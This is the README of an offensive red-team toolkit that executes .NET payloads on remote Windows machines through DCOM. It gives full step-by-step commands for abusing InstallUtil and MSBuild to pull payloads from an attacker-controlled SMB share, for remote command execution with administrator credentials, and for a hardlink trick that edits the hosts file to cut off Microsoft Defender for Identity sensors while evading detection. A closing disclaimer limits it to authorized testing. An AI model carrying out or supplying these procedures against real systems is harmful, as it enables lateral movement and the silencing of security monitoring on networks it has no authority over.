# DCOM .NET Assembly Loader

A toolkit for loading and executing .NET assemblies on remote Windows systems via DCOM, designed for red team operations and security research.

## Table of Contents

- [Overview](#overview)
- [Attack Scenario](#attack-scenario)
- [Files Description](#files-description)
- [Requirements](#requirements)
- [Installation](#installation)
- [Payload Compilation](#payload-compilation)
- [Execution Methods](#execution-methods)
  - [Method 1: DCOM + InstallUtil + UNC](#method-1-dcom--installutil--unc-no-file-on-target)
  - [Method 2: DCOM + InstallUtil + Temp File](#method-2-dcom--installutil--temp-file)
  - [Method 3: DCOM + MSBuild + UNC](#method-3-dcom--msbuild--unc-no-file-on-target)
  - [Method 4: DCOM + MSBuild + Temp File](#method-4-dcom--msbuild--temp-file)
  - [Method 5: Pure Reflective CLR Hosting](#method-5-pure-reflective-clr-hosting-experimental)
  - [Method 6: DCOM Direct Command](#method-6-dcom-direct-command-execution)
- [Hardlink Attack Flow](#hardlink-attack-flow)
- [Detection Comparison](#detection-comparison)
- [Troubleshooting](#troubleshooting)
- [References](#references)

---

## Overview

This toolkit provides multiple methods for executing .NET assemblies on remote Windows systems using DCOM (Distributed Component Object Model). The primary use case demonstrated is creating a hardlink to bypass EDR monitoring of the Windows hosts file.

### Key Features

| Feature | Description |
|---------|-------------|
| No PowerShell | Avoids PowerShell logging and AMSI |
| No cmd.exe in some methods | Reduces command-line logging artifacts |
| No file on disk (UNC methods) | Assembly loaded from network share |
| Multiple DCOM objects | MMC20, ShellWindows, ShellBrowserWindow |
| .NET native execution | Uses InstallUtil, MSBuild, RegAsm LOLBins |

---

## Attack Scenario

The primary scenario demonstrated is bypassing Microsoft Defender for Identity (MDI) by:

1. Creating a hardlink to the hosts file (bypasses MDE tampering detection when done via hardlink)
2. Modifying the hardlinked file to block MDI sensor communication
3. MDI alerts stop while MDE only sees the initial hardlink creation

```
┌─────────────────────────────────────────────────────────────────────┐
│                        Attack Flow                                   │
├─────────────────────────────────────────────────────────────────────┤
│                                                                      │
│  Attacker                              Target DC                     │
│  ────────                              ─────────                     │
│                                                                      │
│  1. DCOM Connect ──────────────────────► RPC/135                    │
│                                                                      │
│  2. Execute Payload ───────────────────► InstallUtil/MSBuild        │
│     (via MMC20.Application)                    │                     │
│                                                ▼                     │
│  3. Payload runs ◄─────────────────────  CreateHardLinkW()          │
│                                          hosts → hosts2              │
│                                                                      │
│  4. SMB Write ─────────────────────────► Modify hosts2              │
│     (Add MDI block entry)                 127.0.0.1 *.atp.azure.com │
│                                                                      │
│  5. MDI Blind ◄────────────────────────  Sensor can't communicate   │
│                                                                      │
└─────────────────────────────────────────────────────────────────────┘
```

---

## Files Description

```
dcom_dotnet_loader/
│
├── README.md                    # This documentation
│
├── Python Scripts
│   ├── dcom_loader_working.py   # Main working implementation (recommended)
│   ├── loader.py                # Full implementation with CLR reflection
│   ├── clr_interfaces.py        # CLR hosting interface definitions
│   └── dcom_dotnet_loader.py    # Core DCOM loader module
│
├── Payload Templates
│   ├── hardlink.cs              # Simple hardlink creator (EXE)
│   ├── payload_installutil.cs   # InstallUtil-compatible payload (DLL)
│   └── payload_msbuild.csproj   # MSBuild inline task (no compilation needed)
│
└── dcom_dotnet_loader.zip       # Complete package
```

---

## Requirements

### Attacker Machine

```bash
# Python 3.8+
python3 --version

# Impacket
pip3 install impacket

# SMB server (for UNC methods)
pip3 install smbprotocol
# Or use Impacket's smbserver.py
```

### Target Machine

- Windows Server 2012+ or Windows 8+
- .NET Framework 4.0+ installed
- DCOM enabled (default)
- RPC port 135 accessible
- SMB port 445 accessible (for file operations)

### Credentials

- Domain Admin or Local Admin on target
- Valid NTLM hash or password

---

## Installation

```bash
# Clone or extract the toolkit
unzip dcom_dotnet_loader.zip
cd dcom_dotnet_loader

# Install dependencies
pip3 install impacket

# Verify
python3 dcom_loader_working.py --help
```

---

## Payload Compilation

### Option A: Simple Hardlink EXE

```bash
# On Windows (attacker machine)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe ^
    /target:exe ^
    /platform:x64 ^
    /optimize ^
    /out:hardlink.exe ^
    hardlink.cs
```

### Option B: InstallUtil DLL (Recommended)

```bash
# On Windows (attacker machine)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe ^
    /target:library ^
    /platform:x64 ^
    /r:System.Configuration.Install.dll ^
    /out:payload.dll ^
    payload_installutil.cs
```

### Option C: MSBuild (No Compilation Needed)

The `payload_msbuild.csproj` file contains inline C# code that MSBuild compiles and executes at runtime. No pre-compilation required.

### Cross-Compile on Linux (using Mono)

```bash
# Install Mono
sudo apt install mono-devel

# Compile
mcs /target:library /out:payload.dll payload_installutil.cs
```

---

## Execution Methods

### Method 1: DCOM + InstallUtil + UNC (No File on Target)

**Best for:** Maximum stealth - no file written to target disk

**Prerequisites:**
- SMB share accessible from target
- Compiled payload.dll

**Step 1: Start SMB Server**

```bash
# Using Impacket
sudo smbserver.py share /path/to/payloads -smb2support

# Or using smbserver with authentication
sudo smbserver.py share /path/to/payloads -username guest -password guest -smb2support
```

**Step 2: Execute via DCOM**

```bash
python3 dcom_loader_working.py 192.168.1.10 \
    -d CORP \
    -u administrator \
    -p 'P@ssw0rd' \
    -a payload.dll \
    -m installutil \
    -s '\\ATTACKER_IP\share\'
```

**What happens:**
```
1. DCOM connects to target
2. MMC20.Application::ExecuteShellCommand runs:
   InstallUtil.exe /logfile= /LogToConsole=false /U \\ATTACKER_IP\share\payload.dll
3. InstallUtil loads DLL from network, executes Uninstall() method
4. Payload creates hardlink
5. No file written to target disk
```
***Note: Group Policy may disable unauthenticated smb request to remote server. In addition, windows may block .NET assembly loaded from remote server. Then this method is not reliable***

---

### Method 2: DCOM + InstallUtil + Temp File

**Best for:** Reliability when SMB share not accessible from target

**Prerequisites:**
- Compiled payload.dll
- SMB access to target C$ share (need local admin)

```bash
python3 dcom_loader_working.py 192.168.1.10 \
    -d CORP \
    -u administrator \
    -p 'P@ssw0rd' \
    -a payload.dll \
    -m installutil
```

**What happens:**
```
1. SMB writes payload.dll to C:\Windows\Temp\<random>.dll
2. DCOM executes InstallUtil.exe /U C:\Windows\Temp\<random>.dll
3. Payload executes
4. SMB deletes the temp file
5. File exists on disk briefly (milliseconds)
```

---

### Method 3: DCOM + MSBuild + UNC (No File on Target)

**Best for:** No pre-compilation needed, inline C# execution

**Step 1: Start SMB Server**

```bash
sudo python3 smbserver.py share /path/to/payloads -smb2support
```

**Step 2: Execute via DCOM**

```bash
python3 dcom_loader_working.py 192.168.1.10 \
    -d CORP \
    -u administrator \
    -p 'P@ssw0rd' \
    -c 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe \\ATTACKER_IP\share\payload_msbuild.csproj' \
    -m mmc
```

**What happens:**
```
1. DCOM connects to target
2. MMC20.Application executes MSBuild.exe with UNC path
3. MSBuild downloads .csproj from attacker share
4. MSBuild compiles inline C# code in memory
5. Code executes, creates hardlink
6. No file on target disk
```

---

### Method 4: DCOM + MSBuild + Temp File

**Best for:** When UNC paths are blocked

```bash
# First, copy the csproj file via SMB
smbclient //192.168.1.10/C$ -U 'CORP\administrator%P@ssw0rd' -c 'put payload_msbuild.csproj Windows\Temp\build.csproj'

# Execute via DCOM
python3 dcom_loader_working.py 192.168.1.10 \
    -d CORP \
    -u administrator \
    -p 'P@ssw0rd' \
    -c 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe C:\Windows\Temp\build.csproj' \
    -m mmc

# Cleanup
smbclient //192.168.1.10/C$ -U 'CORP\administrator%P@ssw0rd' -c 'del Windows\Temp\build.csproj'
```

---

### Method 5: Pure Reflective CLR Hosting (Experimental)

**Best for:** Maximum stealth - no LOLBins, pure memory execution

**Note:** This method is experimental and may not work on all targets due to complex DCOM marshaling requirements.

```bash
python3 dcom_loader_working.py 192.168.1.10 \
    -d CORP \
    -u administrator \
    -p 'P@ssw0rd' \
    -a payload.dll \
    -m reflective
```

**What happens:**
```
1. DCOM connects to target
2. CoCreateInstance(CLRMetaHost)
3. ICLRMetaHost::GetRuntime("v4.0.30319")
4. ICLRRuntimeInfo::GetInterface(ICorRuntimeHost)
5. ICorRuntimeHost::Start()
6. ICorRuntimeHost::GetDefaultDomain() → _AppDomain
7. _AppDomain::Load_3(byte[]) → _Assembly
8. _Assembly::get_EntryPoint() → _MethodInfo
9. _MethodInfo::Invoke_3(null, null) → Execute
```

**Advantages:**
- No InstallUtil, MSBuild, or other LOLBins
- No file on disk
- No common command-line patterns
- Assembly loaded directly into memory via DCOM

**Challenges:**
- Complex SAFEARRAY marshaling over DCOM
- Interface-specific NDR encoding
- May require custom Impacket extensions

---

### Method 6: DCOM Direct Command Execution

**Best for:** Quick command execution without payloads

```bash
# Execute any command via MMC20.Application
python3 dcom_loader_working.py 192.168.1.10 \
    -d CORP \
    -u administrator \
    -p 'P@ssw0rd' \
    -c 'cmd.exe /c mklink /H C:\Windows\System32\drivers\etc\hosts2 C:\Windows\System32\drivers\etc\hosts' \
    -m mmc
```

**Available DCOM methods:**
- `mmc` - MMC20.Application (most reliable)
- `shellwindows` - ShellWindows
- `shellbrowser` - ShellBrowserWindow

---

## Hardlink Attack Flow

### Complete Attack Example

```bash
# Step 1: Compile payload
csc.exe /target:library /r:System.Configuration.Install.dll /out:payload.dll payload_installutil.cs

# Step 2: Start SMB server
sudo python3 smbserver.py share . -smb2support

# Step 3: Create hardlink via DCOM
python3 dcom_loader_working.py 192.168.1.10 \
    -d CORP \
    -u administrator \
    -p 'P@ssw0rd' \
    -a payload.dll \
    -m installutil \
    -s '\\ATTACKER_IP\share\payload.dll'

# Step 4: Modify hosts2 via SMB (bypasses MDE monitoring)
smbclient //192.168.1.10/C$ -U 'CORP\administrator%P@ssw0rd' -c \
    'put hosts_block.txt Windows\System32\drivers\etc\hosts2'

# Where hosts_block.txt contains:
# 127.0.0.1    redbear96sensorapi.atp.azure.com
# 127.0.0.1    <workspace>sensorapi.atp.azure.com
```

### Why This Works

| Action | MDE Detection |
|--------|---------------|
| Modify hosts directly | ✅ Tampering alert (pattern-matched) |
| Create hardlink | ⚠️ May alert (mklink command) |
| Modify hardlink (hosts2) | ❌ No alert (not monitored path) |
| CreateHardLinkW API call | ❌ No alert (no command line) |

---

## Detection Comparison

| Method | File on Disk | PowerShell | LOLBin | Command Line | Detection Level |
|--------|--------------|------------|--------|--------------|-----------------|
| InstallUtil + UNC | ❌ No | ❌ No | InstallUtil | Yes | 🟡 Medium |
| InstallUtil + Temp | ⚠️ Brief | ❌ No | InstallUtil | Yes | 🟡 Medium |
| MSBuild + UNC | ❌ No | ❌ No | MSBuild | Yes | 🟡 Medium |
| MSBuild + Temp | ⚠️ Brief | ❌ No | MSBuild | Yes | 🟡 Medium |
| Reflective CLR | ❌ No | ❌ No | ❌ None | ❌ No | 🟢 Low |
| Direct Command | ❌ No | Optional | Varies | Yes | 🔴 High |

### Detection Artifacts by Method

**InstallUtil Method:**
```
Process: InstallUtil.exe
Parent: mmc.exe (or other DCOM host)
Command: InstallUtil.exe /logfile= /LogToConsole=false /U <path>
Network: SMB to attacker (if UNC)
```

**MSBuild Method:**
```
Process: MSBuild.exe
Parent: mmc.exe (or other DCOM host)
Command: MSBuild.exe <path>.csproj
Network: SMB to attacker (if UNC)
```

**Reflective Method:**
```
Process: None (runs in DCOM host)
Parent: N/A
Command: None
Network: DCOM/RPC only
```

---

## Troubleshooting

### Connection Failed

```
[-] Connection failed: [Errno 111] Connection refused
```

**Solution:** Verify RPC port 135 is accessible
```bash
nmap -p 135 192.168.1.10
```

### Access Denied

```
[-] Access denied
```

**Solution:** Verify credentials and permissions
```bash
# Test with smbclient
smbclient //192.168.1.10/C$ -U 'CORP\administrator%P@ssw0rd'
```

### InstallUtil Not Found

```
'InstallUtil.exe' is not recognized
```

**Solution:** Use full path
```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe
```

### UNC Path Blocked

```
Access to the path '\\attacker\share\payload.dll' is denied
```

**Solution:** 
- Check firewall allows outbound SMB
- Use temp file method instead
- Try WebDAV instead of SMB

### .NET Framework Not Installed

```
Could not load file or assembly
```

**Solution:** Verify .NET version on target
```cmd
dir C:\Windows\Microsoft.NET\Framework64\
```

---

## References

- [DCOM Lateral Movement - MDSec](https://www.mdsec.co.uk/2017/02/c-sharp-exec/)
- [InstallUtil LOLBin - LOLBAS](https://lolbas-project.github.io/lolbas/Binaries/Installutil/)
- [MSBuild Inline Tasks - Microsoft](https://docs.microsoft.com/en-us/visualstudio/msbuild/msbuild-inline-tasks)
- [CLR Hosting APIs - Microsoft](https://docs.microsoft.com/en-us/dotnet/framework/unmanaged-api/hosting/)
- [Impacket - SecureAuth](https://github.com/SecureAuthCorp/impacket)

---

## Disclaimer

This toolkit is provided for educational and authorized security testing purposes only. Unauthorized access to computer systems is illegal. Always obtain proper authorization before testing.

---

## License

MIT License - See LICENSE file for details.
